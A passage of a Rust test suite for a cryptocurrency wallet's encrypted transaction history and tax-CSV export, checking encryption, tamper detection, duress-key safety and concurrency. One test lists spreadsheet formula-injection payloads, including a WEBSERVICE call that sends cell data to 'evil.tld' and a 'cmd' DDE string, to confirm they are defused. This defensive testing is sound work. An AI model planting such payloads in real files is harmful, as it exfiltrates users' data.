        assert!(csv.contains(",Cash link,gift"), "{csv}");
    }

    #[test]
    fn tax_csv_quotes_commas_and_defuses_formulas() {
        let csv = tax_csv(
            &[entry(0, "received", 1, "r", "=HYPERLINK(\"x\"), thanks")],
            None,
        );
        assert!(csv.ends_with(",\"'=HYPERLINK(\"\"x\"\"), thanks\"\r\n"));
    }

    #[test]
    fn tax_csv_defuses_formulas_behind_leading_blanks() {
        for (memo, cell) in [
            (
                "=WEBSERVICE(\"http://evil.tld/\"&D2)",
                "\"'=WEBSERVICE(\"\"http://evil.tld/\"\"&D2)\"",
            ),
            (
                "   =WEBSERVICE(\"http://evil.tld/\"&D2)",
                "\"'   =WEBSERVICE(\"\"http://evil.tld/\"\"&D2)\"",
            ),
            (" \u{a0}+1+cmd|x", "' \u{a0}+1+cmd|x"),
            ("\u{feff}@SUM(A1)", "'\u{feff}@SUM(A1)"),
            ("  \u{ff1d}1+1", "'  \u{ff1d}1+1"),
            ("  plain note", "  plain note"),
            ("-", "'-"),
        ] {
            assert_eq!(csv_field(memo), cell, "{memo:?}");
        }
    }

    #[test]
    fn history_keeps_more_than_a_years_payments() {
        let seed = [0x44; 32];
        let mut log = EncryptedActivityLog::default();
        for i in 0..1_000u128 {
            log.record_now("sent", Amount::from_bits(i), format!("tx_{i}"), "");
        }
        let dec = EncryptedActivityLog::decrypt_bytes(&log.encrypt_bytes(&seed, 1), &seed).unwrap();
        assert_eq!(dec.entries().len(), 1_000);
        assert_eq!(dec.entries()[0].reference, "tx_0");

        // V2 ChaCha20-Poly1305 uses fresh 96-bit OS-random nonces even when callers pass the same u64.
        let c1 = log.encrypt_bytes(&seed, 1);
        let c2 = log.encrypt_bytes(&seed, 1);
        assert_eq!(&c1[..8], &HISTORY_MAGIC_V2);
        assert_ne!(c1, c2);
        let mut tampered = c1.clone();
        let mid = tampered.len() / 2;
        tampered[mid] ^= 1;
        assert!(EncryptedActivityLog::decrypt_bytes(&tampered, &seed).is_none());
    }

    fn xcr(n: u128) -> Amount {
        Amount::from_credits(n).unwrap()
    }

    /// Sum of the entries as the CSV signs them, in bits.
    fn net(entries: &[ActivityEntry]) -> i128 {
        entries
            .iter()
            .map(|e| i128::from(flow(&e.kind).1) * i128::try_from(e.amount.bits()).unwrap())
            .sum()
    }

    fn temp_history(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("xcr-book-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        dir.join("wallet.history")
    }

    #[test]
    fn the_book_explains_every_balance_change_once() {
        let seed = [0x55; 32];
        let path = temp_history("explain");
        let mut book = AccountBook::open(&path);

        book.observe(&seed, xcr(10)); // first reading: nothing to explain yet
        assert!(book.entries(&seed).is_empty());

        book.observe(&seed, xcr(35)); // someone paid us
        book.record(&seed, KIND_SENT, xcr(5), "address:aa", "lunch");
        book.observe(&seed, xcr(35)); // the send hasn't shown yet: wait, don't guess
        assert_eq!(book.entries(&seed).len(), 2);
        // The send lands, with a fee.
        book.observe(&seed, Amount::from_bits(xcr(30).bits() - 10_000));
        book.observe(&seed, Amount::from_bits(xcr(30).bits() - 10_000)); // no change, no entry

        let e = book.entries(&seed);
        let kinds: Vec<_> = e.iter().map(|e| e.kind.as_str()).collect();
        assert_eq!(kinds, [KIND_RECEIVED, KIND_SENT, KIND_FEE_OR_OTHER]);
        assert_eq!(e[0].amount, xcr(25));
        assert_eq!(e[2].amount, Amount::from_bits(10_000));
        assert_eq!(net(&e), i128::try_from(xcr(20).bits()).unwrap() - 10_000);
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn money_that_arrives_while_the_app_is_closed_is_recorded() {
        let seed = [0x56; 32];
        let path = temp_history("closed");
        AccountBook::open(&path).observe(&seed, xcr(3));
        let mut reopened = AccountBook::open(&path);
        reopened.observe(&seed, xcr(8));
        let e = reopened.entries(&seed);
        assert_eq!(
            (e.len(), e[0].kind.as_str(), e[0].amount),
            (1, KIND_RECEIVED, xcr(5))
        );
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn an_action_that_never_lands_is_given_up_on() {
        let seed = [0x57; 32];
        let path = temp_history("never");
        let mut book = AccountBook::open(&path);
        book.observe(&seed, xcr(10));
        book.record(&seed, KIND_SENT, xcr(4), "address:bb", "");
        for _ in 0..MAX_WAITS_FOR_PENDING {
            book.observe(&seed, xcr(10));
        }
        // The send and its reversal: the history still adds up to no change.
        let e = book.entries(&seed);
        assert_eq!(e.len(), 2);
        assert_eq!(net(&e), 0);
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn wrong_or_duress_key_never_destroys_real_wallet_history() {
        let real_seed = [0x61; 32];
        let duress_seed = [0x62; 32];
        let path = temp_history("duress-preserve");

        // Missing file loads cleanly as empty.
        assert!(
            EncryptedActivityLog::load_checked(&path, &real_seed)
                .unwrap()
                .entries()
                .is_empty()
        );

        EncryptedActivityLog::try_append_and_persist(
            &path,
            &real_seed,
            KIND_RECEIVED,
            xcr(42),
            "tx_real_1",
            "salary",
        )
        .unwrap();

        // Wrong/duress key must fail `load_checked` with InvalidData (NOT empty).
        let err = EncryptedActivityLog::load_checked(&path, &duress_seed).unwrap_err();
        assert_eq!(err.kind(), io::ErrorKind::InvalidData);

        // Appending under the duress/wrong key must fail and NEVER overwrite the real history!
        let err = EncryptedActivityLog::try_append_and_persist(
            &path,
            &duress_seed,
            KIND_SENT,
            xcr(1),
            "tx_decoy",
            "decoy coffee",
        )
        .unwrap_err();
        assert_eq!(err.kind(), io::ErrorKind::InvalidData);
        EncryptedActivityLog::append_and_persist(
            &path,
            &duress_seed,
            KIND_SENT,
            xcr(1),
            "tx_decoy_2",
            "decoy coffee 2",
        );

        // Real wallet's history is completely intact!
        let real_log = EncryptedActivityLog::load_checked(&path, &real_seed).unwrap();
        assert_eq!(real_log.entries().len(), 1);
        assert_eq!(real_log.entries()[0].reference, "tx_real_1");
        assert_eq!(real_log.entries()[0].memo, "salary");

        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn oversized_utf8_strings_are_capped_in_push_str_and_roundtrip_cleanly() {
        let seed = [0x63; 32];
        let path = temp_history("str-cap");
        // Multi-byte UTF-8 character (`é` = 2 bytes, `😀` = 4 bytes) exceeding 4096 bytes.
        let huge_memo = "é😀".repeat(1_200); // 7200 bytes
        assert!(huge_memo.len() > MAX_HISTORY_STR_BYTES);

        // Even if constructed manually bypassing `record_now`, `push_str` must cap at 4096 bytes.
        let manual = EncryptedActivityLog {
            entries: vec![ActivityEntry {
                timestamp_unix: 1_700_000_000,
                kind: KIND_SENT.to_owned(),
                amount: xcr(1),
                reference: "r".repeat(6000),
                memo: huge_memo,
            }],
        };
        manual.save(&path, &seed, 1).unwrap();
        let reloaded = EncryptedActivityLog::load_checked(&path, &seed).unwrap();
        assert_eq!(reloaded.entries().len(), 1);
        assert!(reloaded.entries()[0].reference.len() <= MAX_HISTORY_STR_BYTES);
        assert!(reloaded.entries()[0].memo.len() <= MAX_HISTORY_STR_BYTES);
        assert!(reloaded.entries()[0].memo.starts_with("é😀"));

        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn concurrent_history_appends_preserve_all_entries_under_os_lock() {
        use std::sync::{Arc, Barrier};

        let seed = [0x64; 32];
        let path = temp_history("concurrent");
        let barrier = Arc::new(Barrier::new(8));
        let mut handles = Vec::with_capacity(8);
        for t in 0..8usize {
            let p = path.clone();
            let b = Arc::clone(&barrier);
            handles.push(std::thread::spawn(move || {
                b.wait();
                for i in 0..4usize {
                    EncryptedActivityLog::try_append_and_persist(
                        &p,
                        &seed,
                        KIND_SENT,
                        Amount::from_bits(1),
                        format!("t{t}_i{i}"),
                        "",
                    )
                    .unwrap();
                }
            }));
        }
        for h in handles {
            h.join().unwrap();
        }
        let log = EncryptedActivityLog::load_checked(&path, &seed).unwrap();
        assert_eq!(log.entries().len(), 32);
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn segmented_history_migrates_legacy_monolithic_and_reads_tail_without_draining() {
        let seed = [0x65; 32];
        let path = temp_history("legacy-migrate");

        // Write a legacy monolithic XCRHIST2 file directly.
        let mut legacy = EncryptedActivityLog::default();
        legacy.record_now(KIND_RECEIVED, xcr(10), "legacy_tx_0", "from 2027");
        let legacy_bytes = legacy.encrypt_bytes(&seed, 1);
        xcr_secrets::write_owner_only_file(&path, &legacy_bytes).unwrap();

        // Wrong key refuses migration and leaves legacy file intact.
        assert_eq!(
            EncryptedActivityLog::try_append_and_persist(
                &path,
                &[0x66; 32],
                KIND_SENT,
                xcr(1),
                "bad",
                ""
            )
            .unwrap_err()
            .kind(),
            io::ErrorKind::InvalidData
        );
        assert!(path.exists());

        // Real key migrates legacy entry and appends new entries in O(1) segments.
        for i in 1..=5u128 {
            EncryptedActivityLog::try_append_and_persist(
                &path,
                &seed,
                KIND_SENT,
                Amount::from_bits(i),
                format!("seg_tx_{i}"),
                "coffee",
            )
            .unwrap();
        }
        assert!(!path.exists(), "legacy file removed after migration");
        assert!(EncryptedSegmentedLog::has_segments(&path));
        assert_eq!(
            EncryptedActivityLog::total_entries_checked(&path, &seed).unwrap(),
            6
        );
        let tail = EncryptedActivityLog::read_tail_checked(&path, &seed, 2).unwrap();
        assert_eq!(tail.len(), 2);
        assert_eq!(tail[0].reference, "seg_tx_4");
        assert_eq!(tail[1].reference, "seg_tx_5");
        let all = EncryptedActivityLog::load_checked(&path, &seed).unwrap();
        assert_eq!(all.entries().len(), 6);
        assert_eq!(all.entries()[0].reference, "legacy_tx_0");
        assert_eq!(all.entries()[5].reference, "seg_tx_5");
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }
}
